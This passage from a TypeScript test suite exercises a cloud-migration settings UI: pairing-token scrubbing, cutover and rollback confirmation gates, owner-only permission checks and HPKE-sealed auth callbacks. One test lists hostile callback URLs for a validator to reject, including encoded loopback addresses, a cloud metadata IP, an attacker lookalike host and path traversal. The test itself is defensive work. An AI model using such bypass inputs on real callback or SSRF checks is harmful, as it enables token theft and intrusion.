      byAction(el, 'skip-cloud-providers')!.click();
      assert.equal(drw.getStep(), 4);
      const openLink = byPart(el, 'open-cloud-workbench')!;
      assert.equal(openLink.href, 'https://imp.private.ts.net/');
      assert.equal(openLink.rel, 'noopener noreferrer');
      assert.equal(lsWrites, 0, 'zero localStorage writes');
      drw.dispose();
    } finally {
      g['fetch'] = prevFetch;
      g['localStorage'] = prevLs;
    }
  });

  it('3. polls Step 2 readiness in live mode, scrubs pairing token on connect/error, stops on close, and keeps Step 3 transfer unchecked', async () => {
    const fdoc = new FakeDocument();
    let probes = 0;
    let connectedTok = '';
    const pairTok = 'LIVE_PAIR_TOK_42';
    const drw = launcher.mountCloudLauncherDrawer(fdoc.body as unknown as HTMLElement, {
      pollIntervalMs: 25,
      api: {
        async probeTarget(targetUrl) {
          probes++;
          return {
            target_url: targetUrl,
            ready: probes >= 2,
            readyz_status: probes >= 2 ? 200 : 503,
            hello_status: probes >= 2 ? 200 : 503,
            store_ok: probes >= 2,
            instance_id: 'inst_abc',
            store_uid: 'suid_abc',
          };
        },
        async connectTarget(req) {
          connectedTok = req.pairing_token ?? '';
          return {
            target_url: req.target_url,
            instance_id: 'inst_abc',
            store_uid: 'suid_abc',
            secret_key: 'cloud_target_inst_abc',
            connected_at_utc: '2026-12-28T04:00:00Z',
          };
        },
        async startInlineMirror() {
          return { phase: 'caught_up', snapshotProgressPct: 100, lagEvents: 0, parityMatch: true, cutoverEligible: true };
        },
      },
    });
    const el = drw.element as unknown as FakeElement;
    drw.open(2);
    byPart(el, 'cloud-target-input')!.value = `https://imp.live.ts.net/?pair=${pairTok}`;
    byAction(el, 'connect-cloud-target')!.click();
    assert.ok(byPart(el, 'cloud-connect-status')?.textContent.includes('Waiting for TLS & PostgreSQL'));
    await flush(80);
    assert.equal(probes, 2);
    assert.equal(connectedTok, pairTok);
    assert.equal(byPart(el, 'cloud-connect-status')?.dataset['phase'], 'ready');
    assert.equal(el.textContent.includes(pairTok), false);

    drw.setStep(3);
    assert.equal(drw.isTransferSecretsSelected(), false);
    assert.equal(byPart(el, 'transfer-secrets-toggle')?.checked, false);

    drw.setStep(4);
    byAction(el, 'mirror-migrate-local')!.click();
    await flush(20);
    assert.equal(byPart(el, 'cloud-inline-parity-badge')?.textContent, 'SHA-256 Parity Verified');
    drw.dispose();

    // Error echoing pairing token is scrubbed & close() stops polling.
    let errProbes = 0;
    const drwErr = launcher.mountCloudLauncherDrawer(fdoc.body as unknown as HTMLElement, {
      pollIntervalMs: 25,
      api: {
        async probeTarget(u) {
          errProbes++;
          return { target_url: u, ready: true, readyz_status: 200, hello_status: 200, store_ok: true };
        },
        async connectTarget() {
          throw new Error(`bad token ${pairTok} on ?pair=${pairTok}`);
        },
      },
    });
    const errEl = drwErr.element as unknown as FakeElement;
    drwErr.open(2);
    byPart(errEl, 'cloud-target-input')!.value = `https://imp.err.ts.net/?pair=${pairTok}`;
    byAction(errEl, 'connect-cloud-target')!.click();
    await flush(20);
    assert.equal(errProbes, 1);
    assert.equal(errEl.textContent.includes(pairTok), false);
    drwErr.dispose();

    let slowProbes = 0;
    const drwSlow = launcher.mountCloudLauncherDrawer(fdoc.body as unknown as HTMLElement, {
      pollIntervalMs: 25,
      api: {
        async probeTarget(u) {
          slowProbes++;
          return { target_url: u, ready: false, readyz_status: 503, hello_status: 503, store_ok: false };
        },
        async connectTarget() { throw new Error('unreachable'); },
      },
    });
    const slowEl = drwSlow.element as unknown as FakeElement;
    drwSlow.open(2);
    byPart(slowEl, 'cloud-target-input')!.value = 'https://imp.slow.ts.net';
    byAction(slowEl, 'connect-cloud-target')!.click();
    await flush(10);
    drwSlow.close();
    const afterClose = slowProbes;
    await flush(70);
    assert.equal(slowProbes, afterClose, 'polling must stop immediately on close()');
    drwSlow.dispose();
  });

  it('4. renders health/egress meters, gates Cutover & OneWay <imp-confirm-gate> with params_sha256, streams SSE, and supports Rollback (T-CLOUD-13)', async () => {
    // Pure eligibility matrix.
    assert.equal(cloudSettings.evaluateCutoverEligibility(makeMirror()).eligible, true);
    assert.equal(cloudSettings.evaluateCutoverEligibility(makeMirror({ lag_events: 3 })).eligible, false);
    assert.equal(cloudSettings.evaluateCutoverEligibility(makeMirror({ parity: { ...makeMirror().parity!, match: false, mismatch_sections: ['blobs'] } })).eligible, false);
    assert.equal(cloudSettings.evaluateCutoverEligibility(makeMirror({ parity: { ...makeMirror().parity!, verified_at_seq: 48209 } })).eligible, false);
    assert.equal(cloudSettings.evaluateCutoverEligibility(makeMirror({ redact_secrets: true })).eligible, false);
    assert.equal(cloudSettings.evaluateCutoverEligibility(makeMirror({ include_blobs: false })).eligible, false);
    assert.equal(cloudSettings.evaluateCutoverEligibility(makeMirror({ last_error: 'boom' })).eligible, false);
    assert.equal(cloudSettings.evaluateCutoverEligibility(makeMirror({ phase: 'tailing' })).eligible, false);
    assert.equal(cloudSettings.evaluateCutoverEligibility(makeMirror({ cutover_eligible: false })).eligible, false);

    const fdoc = new FakeDocument();
    const host = fdoc.createElement('div');
    const gate = fdoc.createElement('imp-confirm-gate');
    fdoc.body.append(host, gate);
    const ac = new AbortController();

    let curHealth = makeHealth();
    let curMirror: MirrorStatus | null = makeMirror({ lag_events: 3, lag_ms: 1200, phase: 'tailing', cutover_eligible: false });
    let curMig: MigrationStatus | null = null;
    let sseEmit: ((ev: CloudSseEvent) => void) | null = null;
    let sseClosed = false;
    const patches: unknown[] = [];
    const cutovers: Array<{ params: unknown; approval: OneWayApprovalMeta }> = [];
    const rollbacks: Array<{ params: unknown; approval: OneWayApprovalMeta }> = [];
    const starts: Array<{ params: unknown; approval: OneWayApprovalMeta }> = [];

    const api: CloudSettingsApi = {
      async getHealth() { return curHealth; },
      async patchHealth(req) {
        patches.push(req);
        curHealth = {
          ...curHealth,
          ...(req.egress_conserve_enabled !== undefined ? { egress_conserve_enabled: req.egress_conserve_enabled } : {}),
          ...(req.dismiss_free_tier_notice ? { free_tier_expiry: { ...curHealth.free_tier_expiry!, dismissed: true, notice_active: false } } : {}),
        };
        return curHealth;
      },
      async probeTarget(u) { return { target_url: u, ready: true, readyz_status: 200, hello_status: 200, store_ok: true, instance_id: 'inst_1', store_uid: 'suid_1' }; },
      async connectTarget(req) { return { target_url: req.target_url, instance_id: 'inst_1', store_uid: 'suid_1', secret_key: 'k', connected_at_utc: '2026-12-28T04:00:00Z' }; },
      async getMirrorStatus() { return curMirror; },
      async startMirror(params, approval) { starts.push({ params, approval }); return curMirror!; },
      async stopMirror() { curMirror = { ...curMirror!, phase: 'stopped', cutover_eligible: false }; return curMirror; },
      async getMigrationStatus() { return curMig; },
      async planMigration() {
        return {
          ok: true,
          eligible: true,
          source: 'sqlite:///var/lib/impromptu/store.db',
          target: 'https://imp.example.ts.net',
          head_seq: 48210,
          parity_digest: DIGEST,
          active_turn_count: 2,
          drain_timeout_secs: 15,
          rollback_mode: 'source-resume',
        };
      },
      async cutoverMigration(params, approval) {
        cutovers.push({ params, approval });
        curMig = {
          ok: true,
          status: 'completed',
          target_url: 'https://imp.example.ts.net',
          manifest: '/var/lib/impromptu/backups/cutover-1/manifest.json',
          fence_seq: 48210,
          promoted_seq: 48211,
          target_head_seq: 48211,
          read_only_fenced: true,
        };
        return curMig;
      },
      async rollbackMigration(params, approval) {
        rollbacks.push({ params, approval });
        curMig = { ok: true, status: 'rolled_back', rolled_back: true, read_only_fenced: false };
        return curMig;
      },
      subscribeEvents(onEv) {
        sseEmit = onEv;
        return () => { sseClosed = true; };
      },
    };

    const ctrl = cloudSettings.mountCloudSettings(host as unknown as HTMLElement, {
      api,
      getApprovedBy: () => 'alice',
      confirmGate: gate as unknown as import('@imp/components/confirm_gate').ImpConfirmGate,
      availableSecrets: [{ scope: 'plugin', key: 'ANTHROPIC_API_KEY', provider: 'claude' }],
      signal: ac.signal,
    });
    await flush(20);

    // Health & egress meters.
    assert.ok(byPart(host, 'cloud-backend-badge')?.textContent.includes('PostgreSQL 16'));
    assert.equal(byPart(host, 'cloud-ingress-badge')?.textContent, 'Tailscale \u00b7 0 open ports');
    assert.equal(byPart(host, 'cloud-egress-badge')?.textContent, 'Egress conserve');
    assert.equal(byPart(host, 'cloud-reboot-badge')?.textContent, 'Security reboot required');
    assert.ok(byPart(host, 'cloud-meter-ram'));
    const swapTile = byPart(host, 'cloud-meter-swap')!;
    const swapMeter = findAll(swapTile, (n) => n.localName === 'imp-meter')[0]!;
    assert.ok(swapMeter.label.includes('zram active'));
    assert.equal(swapMeter.format, 'percent');
    assert.equal(findAll(swapTile, (n) => n.classList.contains('imp-wb-cloud-sb')).length, 0, 'no duplicate manual meter header');
    assert.ok(byPart(host, 'cloud-meter-disk'));
    assert.ok(byPart(host, 'cloud-meter-egress')?.textContent.includes('920 / 1,024 MiB'));
    assert.ok(findAll(host, (n) => n.localName === 'imp-button' && n.variant === 'primary').length <= 1, '<= 1 primary CTA in Settings');
    assert.ok(byPart(host, 'cloud-health-meta')?.textContent.includes('PG pool: max 12'));
    assert.ok(byPart(host, 'cloud-expiry-notice')?.textContent.includes('18 days'));
    byAction(host, 'dismiss-expiry-notice')!.click();
    await flush(15);
    assert.equal(byPart(host, 'cloud-expiry-notice'), undefined);
    assert.deepEqual(patches[0], { dismiss_free_tier_notice: true });

    // Conserve toggle calls patchHealth.
    const sw = byPart(host, 'cloud-egress-conserve-toggle')!;
    sw.checked = false;
    sw.dispatchEvent({ type: 'imp-change' });
    await flush(15);
    assert.deepEqual(patches[1], { egress_conserve_enabled: false });

    // Secret transfer unchecked by default.
    assert.equal(ctrl.isSecretTransferChecked(), false);
    assert.equal(byPart(host, 'cloud-secret-transfer-checkbox')?.checked, false);
    assert.equal(byPart(host, 'cloud-secret-transfer-list'), undefined);

    // Cutover disabled while lag_events == 3.
    let cutBtn = byAction(host, 'cutover-to-target')!;
    assert.equal(cutBtn.disabled, true);
    assert.equal(cutBtn.getAttribute('aria-disabled'), 'true');
    assert.equal(byPart(host, 'cloud-parity-badge')?.dataset['tone'], 'warn');

    // Malformed SSE ignored.
    assert.equal(cloudSettings.parseCloudSseFrame('state_mirror_progress', '{not-json'), null);
    assert.equal(cloudSettings.parseCloudSseFrame('other_event', '{}'), null);

    // SSE: parity mismatch -> red badge, still disabled.
    sseEmit!(cloudSettings.parseCloudSseFrame('state_mirror_progress', JSON.stringify(
      makeMirror({ cutover_eligible: false, parity: { ...makeMirror().parity!, match: false, mismatch_sections: ['blobs', 'edges'] } }),
    ))!);
    cutBtn = byAction(host, 'cutover-to-target')!;
    assert.equal(cutBtn.disabled, true);
    assert.equal(byPart(host, 'cloud-parity-badge')?.dataset['tone'], 'danger');
    assert.ok(byPart(host, 'cloud-parity-badge')?.textContent.includes('blobs, edges'));

    // SSE: caught up + parity match -> green badge, 7 sections, head_seq unchanged, Cutover enabled.
    sseEmit!(cloudSettings.parseCloudSseFrame('state_mirror_progress', JSON.stringify(makeMirror()))!);
    assert.equal(ctrl.getMirrorStatus()?.source?.head_seq, 48210);
    assert.equal(byPart(host, 'cloud-parity-badge')?.textContent, 'SHA-256 Parity Verified');
    assert.equal(byPart(host, 'cloud-parity-badge')?.dataset['tone'], 'ok');
    assert.equal(findAll(byPart(host, 'cloud-parity-sections')!, (n) => n.localName === 'li').length, 7);
    cutBtn = byAction(host, 'cutover-to-target')!;
    assert.equal(cutBtn.disabled, false);
    assert.equal(cutBtn.getAttribute('aria-disabled'), 'false');

    // Start mirror OneWay gate: cancel dispatches 0 mutations.
    byAction(host, 'start-live-mirror')!.click();
    await flush(15);
    assert.equal(gate.open, true);
    assert.equal(gate.requireTrusted, true);
    assert.equal(gate.reversibility, 'one-way');
    gate.onCancel!();
    gate.open = false;
    await flush(10);
    assert.equal(starts.length, 0);
    assert.equal(gate.intent, null, 'shared confirmGate.intent must be cleared after close');

    // Cutover OneWay gate: cancel -> 0 mutations, then confirm with opt-in secret transfer.
    byAction(host, 'cutover-to-target')!.click();
    await flush(15);
    assert.equal(gate.open, true);
    const skipIntent = gate.intent as ConfirmIntent;
    assert.equal(skipIntent.commandId, 'state.migrate_cutover');
    assert.ok(skipIntent.details?.some((d) => d.key === 'Secrets mode' && d.value.startsWith('skip')));
    assert.ok(skipIntent.details?.some((d) => d.key === 'params_sha256' && d.value.length === 64));
    gate.onCancel!();
    gate.open = false;
    await flush(10);
    assert.equal(cutovers.length, 0);

    // Enable opt-in HPKE secret transfer.
    const secCb = byPart(host, 'cloud-secret-transfer-checkbox')!;
    secCb.checked = true;
    secCb.dispatchEvent({ type: 'imp-change' });
    const keyCb = byPart(host, 'cloud-secret-key-checkbox')!;
    keyCb.checked = true;
    keyCb.dispatchEvent({ type: 'imp-change' });
    const claudeCb = findAll(host, (n) => n.dataset['part'] === 'cloud-provider-auth-checkbox' && n.dataset['provider'] === 'claude')[0]!;
    claudeCb.checked = true;
    claudeCb.dispatchEvent({ type: 'imp-change' });

    byAction(host, 'cutover-to-target')!.click();
    await flush(15);
    const txIntent = gate.intent as ConfirmIntent;
    const shownHash = txIntent.details?.find((d) => d.key === 'params_sha256')?.value;
    assert.ok(shownHash);
    gate.onConfirm!();
    gate.open = false;
    await flush(20);
    assert.equal(cutovers.length, 1);
    const expectedHash = await sha256HexCanonicalJson(cutovers[0]!.params);
    assert.equal(cutovers[0]!.approval.params_sha256, expectedHash);
    assert.equal(shownHash, expectedHash);
    assert.equal((cutovers[0]!.params as Record<string, unknown>)['secrets'], 'transfer');
    assert.deepEqual((cutovers[0]!.params as Record<string, unknown>)['secret_keys'], ['ANTHROPIC_API_KEY']);
    assert.deepEqual((cutovers[0]!.params as Record<string, unknown>)['include_provider_auth'], ['claude']);

    // Post-cutover: Open Cloud Workbench -> + Rollback to Previous Instance (source-resume) + read-only banner.
    assert.equal(byPart(host, 'open-cloud-workbench')?.textContent, 'Open Cloud Workbench ->');
    assert.equal(byAction(host, 'rollback-migration')?.textContent, 'Rollback to Previous Instance');
    assert.ok(byPart(host, 'cloud-rollback-mode')?.textContent.includes('source-resume'));
    assert.ok(byPart(host, 'cloud-migrated-banner')?.textContent.includes('is read-only'));

    // SSE: 5 new target events -> freeze-reverse rollback with OneWay gate + snake_case wire mode.
    sseEmit!({
      kind: 'state_migration_progress',
      payload: { ...curMig!, target_head_seq: 48216, step: 8 },
    });
    assert.ok(byPart(host, 'cloud-rollback-mode')?.textContent.includes('freeze-reverse (5 new events'));
    assert.equal(findAll(byPart(host, 'cloud-cutover-steps')!, (n) => n.localName === 'li').length, 8);
    byAction(host, 'rollback-migration')!.click();
    await flush(15);
    assert.equal(gate.open, true);
    assert.equal((gate.intent as ConfirmIntent).commandId, 'state.migrate_rollback');
    gate.onConfirm!();
    gate.open = false;
    await flush(20);
    assert.equal(rollbacks.length, 1);
    assert.equal((rollbacks[0]!.params as Record<string, unknown>)['mode'], 'freeze_reverse');
    assert.equal(rollbacks[0]!.approval.params_sha256, await sha256HexCanonicalJson(rollbacks[0]!.params));

    ac.abort();
    assert.equal(sseClosed, true, 'SSE stream must close on abort');

    // Owned #workbench-cloud-confirm (no opts.confirmGate): cancel -> 0 starts, confirm -> 1 start, abort removes gate.
    const ownDoc = new FakeDocument();
    const ownHost = ownDoc.createElement('div');
    ownDoc.body.append(ownHost);
    const ownAc = new AbortController();
    curMig = null;
    curMirror = makeMirror({ lag_events: 0, phase: 'caught_up', cutover_eligible: true });
    const startsBefore = starts.length;
    cloudSettings.mountCloudSettings(ownHost as unknown as HTMLElement, {
      api,
      getApprovedBy: () => 'alice',
      signal: ownAc.signal,
    });
    await flush(20);
    const ownGate = ownDoc.getElementById('workbench-cloud-confirm');
    assert.ok(ownGate, 'mountCloudSettings must create #workbench-cloud-confirm when confirmGate is omitted');
    assert.equal(ownGate.reversibility, 'one-way');
    assert.equal(ownGate.requireTrusted, true);
    byAction(ownHost, 'start-live-mirror')!.click();
    await flush(15);
    assert.equal(ownGate.open, true);
    ownGate.onCancel!();
    ownGate.open = false;
    await flush(10);
    assert.equal(starts.length, startsBefore, 'cancelling #workbench-cloud-confirm must not start mirror');
    byAction(ownHost, 'start-live-mirror')!.click();
    await flush(15);
    assert.equal(ownGate.open, true);
    ownGate.onConfirm!();
    ownGate.open = false;
    await flush(20);
    assert.equal(starts.length, startsBefore + 1, 'confirming #workbench-cloud-confirm must start mirror');
    ownAc.abort();
    assert.equal(ownDoc.getElementById('workbench-cloud-confirm'), null, 'abort must remove owned #workbench-cloud-confirm');
  });

  it('5. enforces non-Owner read-only topology summary, 403 cutover rejection, and HTTP wire contract', async () => {
    const fdoc = new FakeDocument();
    const host = fdoc.createElement('div');
    fdoc.body.append(host);
    const ac = new AbortController();
    let mirrorReads = 0;
    let cutoverCalls = 0;
    const ctrl = cloudSettings.mountCloudSettings(host as unknown as HTMLElement, {
      api: {
        async getHealth() {
          return {
            schema_version: 1,
            full_metrics: false,
            sampled_at_utc: '2026-12-28T04:00:00Z',
            backend: 'postgres',
            cloud_provider: 'aws',
            connect_mode: 'pairing',
            ingress_mode: 'pairing',
            postgres_mode: 'rds',
            egress_state: 'warning',
            egress_conserve_active: false,
            reboot_required: false,
          };
        },
        async probeTarget() { throw new Error('forbidden'); },
        async connectTarget() { throw new Error('forbidden'); },
        async getMirrorStatus() { mirrorReads++; return null; },
        async startMirror() { throw new Error('forbidden'); },
        async stopMirror() { return null; },
        async planMigration() { return {}; },
        async cutoverMigration() { cutoverCalls++; throw Object.assign(new Error('forbidden'), { status: 403 }); },
        async rollbackMigration() { throw new Error('forbidden'); },
      },
      signal: ac.signal,
    });
    await flush(20);
    assert.equal(mirrorReads, 0);
    assert.ok(byPart(host, 'cloud-readonly-badge'));
    assert.equal(byPart(host, 'cloud-egress-badge')?.textContent, 'Egress warning');
    assert.equal(byPart(host, 'cloud-target-card'), undefined);
    assert.equal(byPart(host, 'cloud-mirror-card'), undefined);
    await ctrl.runAction('cutover');
    assert.equal(cutoverCalls, 0);
    assert.ok(byPart(host, 'cloud-mirror-notice')?.textContent.includes('403'));
    ac.abort();

    // Server-side 403 on cutoverMigration leaves migration null and surfaces 403.
    const host2 = fdoc.createElement('div');
    fdoc.body.append(host2);
    const ac2 = new AbortController();
    const ctrl2 = cloudSettings.mountCloudSettings(host2 as unknown as HTMLElement, {
      confirm: async () => true,
      api: {
        async getHealth() { return makeHealth(); },
        async probeTarget() { throw new Error('unused'); },
        async connectTarget() { throw new Error('unused'); },
        async getMirrorStatus() { return makeMirror(); },
        async startMirror() { throw new Error('unused'); },
        async stopMirror() { return null; },
        async planMigration() { return { ok: true, eligible: true }; },
        async cutoverMigration() { throw Object.assign(new Error('Owner required'), { status: 403 }); },
        async rollbackMigration() { throw new Error('unused'); },
      },
      signal: ac2.signal,
    });
    await flush(20);
    await ctrl2.runAction('cutover');
    assert.equal(ctrl2.getMigrationStatus(), null);
    assert.ok(byPart(host2, 'cloud-mirror-notice')?.textContent.includes('Forbidden (403)'));
    ac2.abort();

    // createHttpCloudSettingsApi wire paths & approval envelope.
    const reqs: Array<{ url: string; method: string; body?: Record<string, unknown> }> = [];
    const client = createImpClient({
      baseUrl: '',
      fetch: async (input, init) => {
        const url = String(input);
        const method = init?.method ?? 'GET';
        const body = typeof init?.body === 'string' ? JSON.parse(init.body) as Record<string, unknown> : undefined;
        reqs.push({ url, method, ...(body ? { body } : {}) });
        if (url.includes('/api/state/migrate/cutover')) {
          return new Response(JSON.stringify({ ok: true, status: 'completed' }), { status: 200, headers: { 'content-type': 'application/json' } });
        }
        return new Response(JSON.stringify(makeMirror()), { status: 200, headers: { 'content-type': 'application/json' } });
      },
    });
    const httpApi = cloudSettings.createHttpCloudSettingsApi(client);
    await httpApi.getMirrorStatus({ verifyDigest: true });
    const params = { mirror_id: 'mir_1', secrets: 'skip' as const, drain_timeout_secs: 15 };
    const ap = await cloudSettings.computeCloudOneWayApproval(params, { approvedBy: 'alice', clientOpId: 'op-123' });
    await httpApi.cutoverMigration(params, ap);
    assert.equal(reqs[0]!.url, '/api/state/mirror?verify_digest=true');
    assert.equal(reqs[1]!.url, '/api/state/migrate/cutover');
    assert.equal(reqs[1]!.body!['approval_ref'], 'confirm-gate:op-123');
    assert.equal(reqs[1]!.body!['params_sha256'], await sha256HexCanonicalJson(params));
    assert.equal(reqs[1]!.body!['confirmed'], true);
    await assert.rejects(
      () => cloudSettings.computeCloudOneWayApproval(params, { approvedBy: 'agent:worker1' }),
      /human:\* Owner/i,
    );
  });

  it('6. validates Path C loopback callbacks with zero echo and seals RFC 9180 HPKE envelopes (INV-CLOUD-07)', async () => {
    const code = 'SECRET_CODE_99_XYZ';
    const state = 'ST_VALID_12345678_ABC';
    const ch = {
      callback_mode: 'loopback_url' as const,
      expected_callback_origin: 'http://localhost:54545',
      expected_callback_path: '/callback',
      remaining_attempts: 3,
    };
    for (const host of ['localhost', '127.0.0.1']) {
      const ok = provMod.validateAuthCallbackInput(`http://${host}:54545/callback?code=${code}&state=${state}`, ch);
      assert.ok(ok && ok.ok, `${host} should be accepted`);
      assert.equal(ok.text, 'Matches localhost:54545/callback');
      assert.equal(ok.text.includes(code), false);
      assert.equal(ok.text.includes(state), false);
    }
    const badInputs = [
      `https://localhost:54545/callback?code=${code}&state=${state}`,
      `http://2130706433:54545/callback?code=${code}&state=${state}`,
      `http://0x7f000001:54545/callback?code=${code}&state=${state}`,
      `http://0177.0.0.1:54545/callback?code=${code}&state=${state}`,
      `http://169.254.169.254:54545/callback?code=${code}&state=${state}`,
      `http://localhost.evil.test:54545/callback?code=${code}&state=${state}`,
      `http://localhost.:54545/callback?code=${code}&state=${state}`,
      `http://127.0.0.1:54546/callback?code=${code}&state=${state}`,
      `http://127.0.0.1:5432/callback?code=${code}&state=${state}`,
      `http://user:pw@localhost:54545/callback?code=${code}&state=${state}`,
      `http://localhost:54545/callback?code=${code}&state=${state}#access_token=FRAG99`,
      `http://localhost:54545/callback/../admin?code=${code}&state=${state}`,
      `http://localhost:54545/callback/%2e%2e/admin?code=${code}&state=${state}`,
      `http://localhost:54545/other?code=${code}&state=${state}`,
      `http://localhost:54545/callback?code=${code}&state=${state}&evil=1`,
      `http://localhost:54545/callback?code=${code}&code=dup&state=${state}`,
      `http://localhost:54545/callback?code=${code}`,
      `http://localhost:54545/callback?state=${state}`,
      `http://localhost:54545/callback?code=${code}&error=access_denied&state=${state}`,
    ];
    for (const bad of badInputs) {
      const res = provMod.validateAuthCallbackInput(bad, ch);
      assert.ok(res && !res.ok, `expected rejection for ${bad}`);
      assert.equal(res.text.includes(code), false);
      assert.equal(res.text.includes(state), false);
      assert.equal(res.text.includes('FRAG99'), false);
    }
    assert.equal(provMod.validateAuthCallbackInput('ABCD-1234-EFGH', { callback_mode: 'oob_code' })?.ok, true);
    assert.equal(
      provMod.validateAuthCallbackInput('https://auth.example.com/callback?code=4%2F0AbCdEfGhIj&state=ST1', { callback_mode: 'oob_code' })?.ok,
      true,
    );
    assert.equal(
      provMod.validateAuthCallbackInput('https://auth.example.com/callback?error=access_denied', { callback_mode: 'oob_code' })?.ok,
      false,
    );
    assert.equal(
      provMod.validateAuthCallbackInput('http://auth.example.com/callback?code=ABCD-1234-EFGH', { callback_mode: 'oob_code' })?.ok,
      false,
    );
    assert.equal(provMod.validateAuthCallbackInput('short', { callback_mode: 'oob_code' })?.ok, false);
    assert.equal(provMod.validateAuthCallbackInput('bad code\nline', { callback_mode: 'oob_code' })?.ok, false);

    const pasted = `http://localhost:54545/callback?code=${code}&state=${state}`;
    const scrubbed = provMod.sanitizeCallbackMessage(`failed for ${pasted} (${code}, ${state})`, pasted);
    assert.equal(scrubbed.includes(code), false);
    assert.equal(scrubbed.includes(state), false);

    // RFC 9180 HPKE Base round-trip against independent node:crypto opener.
    const ecdh = createECDH('prime256v1');
    ecdh.generateKeys();
    const nowMs = Date.now();
    const pubKey = {
      key_id: 'hsk_01',
      boot_id: 'boot_01',
      alg: provMod.ENC_ALG_HPKE_P256_AES256GCM,
      public_key_b64: ecdh.getPublicKey(undefined, 'uncompressed').toString('base64url'),
      expires_at_ms: nowMs + 3_600_000,
    };
    const pt = new TextEncoder().encode(JSON.stringify({ callback_url: pasted }));
    const env = await provMod.sealHostEnvelope(
      pubKey,
      { storeUid: 'suid_test', clientOpId: 'op_1', op: provMod.OP_SETUP_AUTH_CALLBACK_SEALED },
      pt,
      { nowMs },
    );
    assert.equal(JSON.stringify(env).includes(code), false);
    const aad = Buffer.from(`imp-host-seal-v1\0suid_test\0hsk_01\0op_1\0${provMod.OP_SETUP_AUTH_CALLBACK_SEALED}`, 'utf8');
    assert.deepEqual(Buffer.from(provMod.buildHostSealAad({ storeUid: 'suid_test', keyId: 'hsk_01', clientOpId: 'op_1', op: provMod.OP_SETUP_AUTH_CALLBACK_SEALED })), aad);
    const opened = openHpkeWithNodeCrypto(ecdh, env, aad);
    assert.equal(opened.toString('utf8'), JSON.stringify({ callback_url: pasted }));
    assert.throws(() => openHpkeWithNodeCrypto(ecdh, env, Buffer.from('wrong-aad')));
    assert.throws(() => provMod.parseHostSealPublicKey({ ...pubKey, alg: pubKey.alg.toUpperCase() }, nowMs));
    assert.throws(() => provMod.parseHostSealPublicKey({ ...pubKey, expires_at_ms: nowMs }, nowMs));
    assert.throws(() => provMod.buildHostSealAad({ storeUid: 'a\0b', keyId: 'k', clientOpId: 'c', op: 'o' }));

    // Direct-Store submitAuthCallback seals against system:host_seal_key and never writes plaintext.
    const prevDs = g['__impDirectStoreConfig'];
    try {
      let committedRaw = '';
      let sealNode: Record<string, unknown> | null = {
        id: 'system:host_seal_key',
        owner: 'agent:lead',
        body: pubKey,
      };
      let lastCmdId = '';
      const dsClient = createImpClient({
        baseUrl: '',
        fetch: async (input, init) => {
          const url = String(input);
          const bodyStr = typeof init?.body === 'string' ? init.body : '';
          const body = bodyStr ? JSON.parse(bodyStr) as Record<string, unknown> : {};
          if (url.endsWith('/api/v1/read')) {
            const read = body['read'] as Record<string, Record<string, string>> | string;
            if (typeof read === 'object' && read['Node']?.['id'] === 'system:host_seal_key') {
              return new Response(JSON.stringify({ result: { Node: sealNode }, as_of_seq: 1 }), {
                status: 200,
                headers: { 'content-type': 'application/json', 'x-imp-store-uid': 'suid_ds' },
              });
            }
            return new Response(JSON.stringify({
              result: { Node: { id: lastCmdId, tags: ['agent_command', 'status:succeeded'], owner: 'human:alice', body: { status: 'succeeded', result: { ok: true, plugin: 'claude' } }, version: 2, updated_at: 1000 } },
              as_of_seq: 2,
            }), { status: 200, headers: { 'content-type': 'application/json' } });
          }
          if (url.endsWith('/api/v1/commit')) {
            committedRaw = bodyStr;
            const ops = body['ops'] as Array<{ PutNode?: { id: string; body: Record<string, unknown> } }>;
            lastCmdId = ops.find((o) => o.PutNode)!.PutNode!.id;
            return new Response(JSON.stringify({ ok: true, head_seq: 2 }), { status: 200, headers: { 'content-type': 'application/json' } });
          }
          throw new Error(`unexpected ${url}`);
        },
      });
      const binding = dsMod.bindDirectStoreConfig(dsClient, { stores: [{ id: 'main', url: 'https://store.example' }] });
      g['__impDirectStoreConfig'] = binding.config;
      const pApi = provMod.createHttpProviderSetupApi(dsClient);
      const res = await pApi.submitAuthCallback!('claude', { session_id: 'auth_1', callback_url: pasted, confirmed: true });
      assert.equal(res.ok, true);
      assert.equal(committedRaw.includes(code), false, 'zero plaintext code in Store commit');
      assert.equal(committedRaw.includes(state), false, 'zero plaintext state in Store commit');
      const commitObj = JSON.parse(committedRaw) as { ops: Array<{ PutNode: { body: { op: string; client_op_id: string; params: HostSealEnvelope } } }> };
      const cmdBody = commitObj.ops[0]!.PutNode.body;
      assert.equal(cmdBody.op, 'setup.auth_callback_sealed');
      const cmdAad = Buffer.from(`imp-host-seal-v1\0suid_ds\0hsk_01\0${cmdBody.client_op_id}\0setup.auth_callback_sealed`, 'utf8');
      const decPayload = JSON.parse(openHpkeWithNodeCrypto(ecdh, cmdBody.params, cmdAad).toString('utf8')) as Record<string, unknown>;
      assert.equal(decPayload['plugin'], 'claude');
      assert.equal(decPayload['session_id'], 'auth_1');
      assert.equal(decPayload['callback_url'], pasted);
      assert.equal(decPayload['confirmed'], true);
      assert.ok((decPayload['exp_ms'] as number) > nowMs && (decPayload['exp_ms'] as number) <= Date.now() + 60_000);

      // Fail closed on untrusted/empty/omitted owner and missing key (0 commits).
      committedRaw = '';
      for (const badOwner of ['agent:rogue', '', undefined]) {
        sealNode = badOwner === undefined
          ? { id: 'system:host_seal_key', body: pubKey }
          : { id: 'system:host_seal_key', owner: badOwner, body: pubKey };
        await assert.rejects(() => pApi.submitAuthCallback!('claude', { session_id: 'auth_1', callback_url: pasted, confirmed: true }), /untrusted/i);
        assert.equal(committedRaw, '');
      }
      sealNode = null;
      await assert.rejects(() => pApi.submitAuthCallback!('claude', { session_id: 'auth_1', callback_url: pasted, confirmed: true }), /unavailable/i);
      assert.equal(committedRaw, '');

      // Direct-Store createHttpCloudSettingsApi OneWay cutover commits approval: node with params_sha256.
      const dsCloud = cloudSettings.createHttpCloudSettingsApi(dsClient);
      const cutParams = { mirror_id: 'mir_ds', secrets: 'skip' as const, drain_timeout_secs: 15 };
      const cutAp = await cloudSettings.computeCloudOneWayApproval(cutParams, { approvedBy: 'human:alice', clientOpId: 'op-ds-1' });
      await dsCloud.cutoverMigration(cutParams, cutAp);
      const dsOps = (JSON.parse(committedRaw) as { ops: Array<{ PutNode?: { id: string; body: Record<string, unknown> }; PutEdge?: { src: string; dst: string; kind: string } }> }).ops;
      assert.equal(dsOps[0]!.PutNode!.id, 'approval:op-ds-1');
      assert.equal(dsOps[0]!.PutNode!.body['params_sha256'], await sha256HexCanonicalJson(cutParams));
      assert.equal(dsOps[1]!.PutNode!.body['op'], 'state.migrate_cutover');
